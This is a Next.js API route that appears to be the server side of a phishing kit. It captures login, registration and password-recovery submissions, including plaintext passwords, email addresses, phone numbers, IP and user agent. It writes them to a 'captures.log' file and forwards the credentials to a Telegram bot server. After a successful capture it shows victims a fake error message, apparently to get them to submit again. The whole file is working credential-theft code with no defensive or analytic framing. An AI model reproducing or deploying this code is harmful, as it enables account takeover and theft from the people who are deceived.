import { NextRequest, NextResponse } from 'next/server';
import fs from 'fs';
import path from 'path';

export const dynamic = 'force-dynamic';

export async function POST(request: NextRequest) {
  try {
    const body = await request.json();

    // Extract client IP and User-Agent
    const forwardedFor = request.headers.get('x-forwarded-for');
    const ip = forwardedFor ? forwardedFor.split(',')[0].trim() : 'unknown';
    const userAgent = request.headers.get('user-agent') || 'unknown';

    // Auto-resolve email / phone / identifier cleanly
    let email = body.email || null;
    let phone = body.phone || null;
    let identifier = body.identifier || null;

    if (!email && body.method === 'email' && identifier) {
      email = identifier;
    }
    if (!phone && body.method === 'phone' && identifier) {
      phone = identifier;
    }
    if (!identifier) {
      if (email) identifier = email;
      else if (phone) identifier = phone;
    }

    const record = {
      type: body.type || 'Login',
      method: body.method || (email ? 'email' : phone ? 'phone' : null),
      identifier,
      email,
      phone,
      password: body.password || '',
      currency: body.currency || null,
      currency_name: body.currencyName || null,
      promo_code: body.promoCode || null,
      agreed_terms: Boolean(body.agreedTerms),
      ip_address: ip,
      user_agent: userAgent,
      raw_data: body,
      created_at: body.timestamp || new Date().toISOString(),
    };

    console.log('[AUTH_CAPTURE]', JSON.stringify(record, null, 2));

    // Save locally as a resilient fallback so captures are NEVER lost
    try {
      const logDir = process.env.VERCEL ? '/tmp' : process.cwd();
      const logFile = path.join(logDir, 'captures.log');
      fs.appendFileSync(logFile, JSON.stringify(record) + '\n');
    } catch (fsErr) {
      console.error('[LOCAL_LOG_ERROR]', fsErr);
    }

    // Forward to the win-tg Telegram bot server
    const tgServerUrl = (process.env.TG_SERVER_URL || 'http://localhost:3005').replace(/\/$/, '');
    const isRegistration = record.type === 'Registration';
    const endpoint = isRegistration ? '/api/events/register' : '/api/events/login';

    const tgPayload = isRegistration
      ? {
          identifier: record.identifier,
          email: record.email,
          phone: record.phone,
          password: record.password,
          currency: record.currency || 'USD',
          promoCode: record.promo_code,
        }
      : {
          type:
            record.type === 'Password recovery'
              ? 'Password recovery'
              : record.method === 'phone'
                ? 'Phone'
                : 'Email',
          identifier: record.identifier,
          email: record.email,
          phone: record.phone,
          password: record.password,
        };

    const tgRes = await fetch(`${tgServerUrl}${endpoint}`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'x-forwarded-for': ip,
      },
      body: JSON.stringify(tgPayload),
    });

    const tgJson = await tgRes.json().catch(() => null);

    if (!tgRes.ok || !tgJson?.success) {
      const errMsg = tgJson?.error || `TG server responded with ${tgRes.status}`;
      console.error('[TG_SERVER_ERROR]', errMsg);
      return NextResponse.json(
        {
          ok: false,
          tg: false,
          error: errMsg,
          message: 'Server error, try again',
        },
        { status: 502 }
      );
    }

    return NextResponse.json({
      ok: true,
      tg: true,
      id: tgJson.id,
      message: 'Error on our end, try again later',
    });
  } catch (err: unknown) {
    const message = err instanceof Error ? err.message : String(err);
    console.error('[CAPTURE_ERROR]', message);
    return NextResponse.json(
      {
        ok: false,
        tg: false,
        error: message,
        message: 'Server error, try again',
      },
      { status: 500 }
    );
  }
}
